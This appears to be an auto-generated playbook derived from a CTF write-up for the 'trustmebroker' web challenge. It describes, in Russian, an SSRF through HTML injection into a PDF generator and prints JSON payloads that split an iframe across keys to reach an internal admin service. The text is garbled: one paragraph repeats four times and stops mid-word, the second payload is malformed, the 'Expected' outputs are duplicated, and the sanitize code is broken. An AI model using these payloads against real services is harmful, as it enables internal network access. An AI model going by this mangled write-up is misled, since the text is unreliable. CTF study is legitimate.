# trustmebroker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2FBA9D77E48A552`
> Repository: acisoru/ctfcup2025-quals
> Original path: tasks/web/trustmebroker/solve/README.md
> Source: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/web/trustmebroker/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Ctfcup 2025 Quals
**Difficulty:** 

## Description

Для решения таска, нужно было обратить внимание, что /step2 преобразует JSON не в структуру, а в map[string]string. Это намекает на то, что сервер может излишне доверять пользовательскому вводу. Более того, после обработки в сервисе web, map[string]string снова превращается в JSON и отправляется в PDF генератор. Подозрительно, не правда ли? Беря во внимание то, что кроме генерации PDF функционала нет и существует сервис admin (в docker-compose), с которым никак не взаимодействует основной сервис, гуглим PDF Converter pentest и понимаем, что для решения необходимо получить ssrf. Пробуем заинжектить HTML в value передаваемого на сервер JSON, однако жесткая фильтрация не дает этого сделать. Всп

## Concept

Для решения таска, нужно было обратить внимание, что /step2 преобразует JSON не в структуру, а в map[string]string. Это намекает на то, что сервер может излишне доверять пользовательскому вводу. Более того, после обработки в сервисе web, map[string]string снова превращается в JSON и отправляется в PDF генератор. Подозрительно, не правда ли? Беря во внимание то, что кроме генерации PDF функционала нет и существует сервис admin (в docker-compose), с которым никак не взаимодействует основной сервис, гуглим PDF Converter pentest и понимаем, что для решения необходимо получить ssrf. Пробуем заинжектить HTML в value передаваемого на сервер JSON, однако жесткая фильтрация не дает этого сделать. Всп

## Objective

Reproduce the documented solution for trustmebroker and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- trustmebroker writeup
- trustmebroker writeup (command 2)

## Tools

strings, docker

## Phases

### analysis: trustmebroker writeup

Для решения таска, нужно было обратить внимание, что /step2 преобразует JSON не в структуру, а в map[string]string. Это намекает на то, что сервер может излишне доверять пользовательскому вводу. Более того, после обработки в сервисе web, map[string]string снова превращается в JSON и отправляется в PDF генератор. Подозрительно, не правда ли? Беря во внимание то, что кроме генерации PDF функционала нет и существует сервис admin (в docker-compose), с которым никак не взаимодействует основной сервис

```text
func sanitize(a string) string {
	a = strings.ReplaceAll(a, "", "")
	a = strings.ReplaceAll(a, "\"", "")
	a = strings.ReplaceAll(a, "'", "")
	a = strings.ReplaceAll(a, "\\", "")
	cut := 17
	if len(a) < 17 {
		cut = len(a)
	}
	a = a[:cut]
	return a
}
```

**Expected:** {"h1":"xn | * src=xz:xc","xz":"http://127.0.0.1","xc":"9090/agreements$","xn":"iframe","|":"width=700","*":"height=2000","$":"?page=1"}

### analysis: trustmebroker writeup (command 2)

Для решения таска, нужно было обратить внимание, что /step2 преобразует JSON не в структуру, а в map[string]string. Это намекает на то, что сервер может излишне доверять пользовательскому вводу. Более того, после обработки в сервисе web, map[string]string снова превращается в JSON и отправляется в PDF генератор. Подозрительно, не правда ли? Беря во внимание то, что кроме генерации PDF функционала нет и существует сервис admin (в docker-compose), с которым никак не взаимодействует основной сервис

Documented artifact:
{
  "body":"iframe height=kek",
  "kek":"800 width=800 lwe",
  "lwe":"src=http://locmsa"
  "msa":"alhost:9090/agzzz", // или admin:9090
  "zzz":"reements",
  "email":"test@test.test",
  "firstname":"1",
  "middlename":"2",
  "birthdate":"2017-12-12",
  "passport_series":"123",
  "passport_number":"1",
  "passport_issued_by":"2",
  "passport_issued_date":"2012-12-12",
  "address":"1",
  "agree":"1",
  "lastname":"test"
}

**Expected:** {"h1":"xn | * src=xz:xc","xz":"http://127.0.0.1","xc":"9090/agreements$","xn":"iframe","|":"width=700","*":"height=2000","$":"?page=1"}

## Source

- Repository: `acisoru/ctfcup2025-quals`
- Path: `tasks/web/trustmebroker/solve/README.md`
- Commit: `299f6cbd94b6f094eb4c8323d306c7478fdb799a`
- URL: https://github.com/acisoru/ctfcup2025-quals/blob/299f6cbd94b6f094eb4c8323d306c7478fdb799a/tasks/web/trustmebroker/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
